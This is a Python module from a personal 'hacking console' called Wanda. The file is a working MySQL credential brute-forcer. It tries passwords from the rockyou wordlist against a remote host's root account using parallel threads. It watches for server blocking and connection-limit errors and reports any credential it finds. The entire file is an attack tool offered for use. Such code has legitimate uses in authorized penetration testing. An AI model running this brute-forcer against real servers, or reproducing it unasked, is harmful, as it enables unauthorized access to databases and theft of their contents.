# Wanda — personal hacking console
# Created by Saintpeters11 (@Saintp304)
# github.com/saintp304/wanda  ·  © 2026
# MIT license — keep this credit in all copies or derivatives

# modules/cred_mysql_brute.py — REPLACE. Parallel workers, 1129 handling, connect-timeout tuned.
import threading
import time
import logging
from logging import NullHandler
import queue as _q
import pymysql

from core.colors import C, module, info, found, warn, err, success, divider

MODULE_INFO = {
    "name": "cred_mysql_brute",
    "category": "creds",
    "description": "MySQL brute — parallel workers, 1129-aware, backoff",
    "author": "Saintpeters11 (@Saintp304)",
}
OPTIONS = {
    "RHOST": None,
    "RPORT": "3306",
    "USER": "root",
    "WORDLIST": "/data/data/com.termux/files/home/rockyou.txt",
    "DELAY": "0.3",
    "MAX_ATTEMPTS": "5000",
    "THREADS": "4",
    "CONNECT_TIMEOUT": "10",
}
REQUIRED = ["RHOST", "USER", "WORDLIST"]

_lock = threading.Lock()
_state = {
    "found": False,
    "blocked": False,
    "attempts": 0,
    "hits": 0,
    "errors": 0,
}


def _try_one(host, port, user, password, timeout, findings):
    if _state["blocked"] or _state["found"]:
        return False
    try:
        conn = pymysql.connect(host=host, port=int(port), user=user,
                               password=password, connect_timeout=timeout,
                               read_timeout=timeout)
        with _lock:
            found(f"Username - {user} and Password - {password} found.")
            _state["found"] = True
            _state["hits"] += 1
            if findings:
                findings.add_cred(user, password, host, service="mysql")
        conn.close()
        return True
    except pymysql.err.OperationalError as e:
        code = e.args[0] if e.args else None
        if code == 1045:
            return False  # wrong password
        if code == 1129:
            with _lock:
                _state["blocked"] = True
            err("MySQL 1129 — host blocked (max_connect_errors). Unblock: FLUSH HOSTS;")
            return False
        if code == 1040:
            with _lock:
                _state["errors"] += 1
                if _state["errors"] <= 3:
                    warn(f"1040 Too many connections — slowing")
            return False
        with _lock:
            _state["errors"] += 1
            if _state["errors"] <= 3:
                print(f"{C.YELLOW}[!]{C.RESET} error: {e}")
        return False
    except Exception as e:
        with _lock:
            _state["errors"] += 1
            if _state["errors"] <= 3:
                print(f"{C.YELLOW}[!]{C.RESET} error: {e}")
        return False


def _worker(host, port, user, q, delay, timeout, max_attempts, findings):
    while not _state["blocked"] and not _state["found"]:
        try:
            password = q.get(timeout=2)
        except Exception:
            return
        if password is None:
            return
        with _lock:
            if _state["attempts"] >= max_attempts:
                return
            _state["attempts"] += 1

        _try_one(host, port, user, password, timeout, findings)
        time.sleep(delay)
        q.task_done()


def run(options, findings=None):
    logging.getLogger("pymysql").addHandler(NullHandler())
    host = options["RHOST"]
    port = options["RPORT"]
    user = options["USER"]
    wordlist = options["WORDLIST"]
    delay = float(options.get("DELAY", "0.3"))
    max_attempts = int(options.get("MAX_ATTEMPTS", "5000"))
    threads = max(1, min(16, int(options.get("THREADS", "4"))))
    timeout = int(options.get("CONNECT_TIMEOUT", "10"))

    module("MYSQL BRUTE FORCE")
    info(f"Target: {host}:{port}  |  user: {user}")
    info(f"Wordlist: {wordlist}")
    info(f"Delay: {delay}s  |  Threads: {threads}  |  Max attempts: {max_attempts}")

    try:
        with open(wordlist, "r", encoding="latin-1") as fh:
            passwords = [l.strip() for l in fh if l.strip()][:max_attempts]
    except Exception as e:
        err(f"wordlist error: {e}")
        return

    if not passwords:
        err("wordlist empty")
        return

    info(f"loaded {len(passwords)} passwords")

    _state.update({"found": False, "blocked": False, "attempts": 0, "hits": 0, "errors": 0})

    q = _q.Queue()
    for p in passwords:
        q.put(p)

    workers = []
    for _ in range(threads):
        t = threading.Thread(target=_worker,
                             args=(host, port, user, q, delay, timeout, max_attempts, findings),
                             daemon=True)
        t.start()
        workers.append(t)

    start = time.time()
    for t in workers:
        t.join()
    elapsed = time.time() - start

    divider()
    if _state["hits"] > 0:
        success(f"MySQL brute found credential in {_state['attempts']} attempts ({elapsed:.1f}s)")
    elif _state["blocked"]:
        warn(f"host blocked (1129) after {_state['attempts']} attempts")
    else:
        info(f"MySQL brute done — {_state['attempts']} attempts, no matches ({elapsed:.1f}s)")